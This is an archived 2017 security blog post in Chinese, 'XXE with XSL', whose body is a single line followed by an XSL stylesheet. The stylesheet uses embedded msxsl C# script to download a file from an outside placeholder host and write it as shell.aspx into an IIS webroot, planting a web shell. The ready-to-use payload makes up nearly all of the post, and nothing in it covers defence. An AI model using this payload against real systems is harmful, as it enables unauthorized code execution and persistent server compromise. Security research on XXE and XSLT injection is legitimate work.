---
title: XXE with XSL
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/xxe_with_xsl.html
published_at: '2017-02-08'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: 当XXE支持XSL时，可以直接执行命令：写shell123456789101112131415161718192021<?xml version='1.0'?><xsl:stylesheet version="1.0"xmlns:xsl="http://www.w3.org/1999/XSL/Transform"xml...
license: 版权归原作者所有
content_hash: sha256:25afe809a899f94b4925143e589463e5e80e41d4e9b47de0dca4f48a81079ff9
---

> **原文标题**：XXE with XSL
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/xxe_with_xsl.html>
> **发布日期**：2017-02-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

当XXE支持XSL时，可以直接执行命令：
写shell

```xml
<?xml version='1.0'?>
<xsl:stylesheet version="1.0"
xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
xmlns:msxsl="urn:schemas-microsoft-com:xslt"
xmlns:user="http://mycompany.com/mynamespace">
<msxsl:script language="C#" implements-prefix="user">
<![CDATA[
public string xml()
{
    System.Net.WebClient webClient = new System.Net.WebClient();
    webClient.DownloadFile("https://x.x.x.x/shell.txt",
                       @"c:\inetpub\wwwroot\shell.aspx");

    return "Exploit Success";
}
]]>
</msxsl:script>
<xsl:template match="/">
<xsl:value-of select="user:xml()"/>
</xsl:template>
</xsl:stylesheet>
```
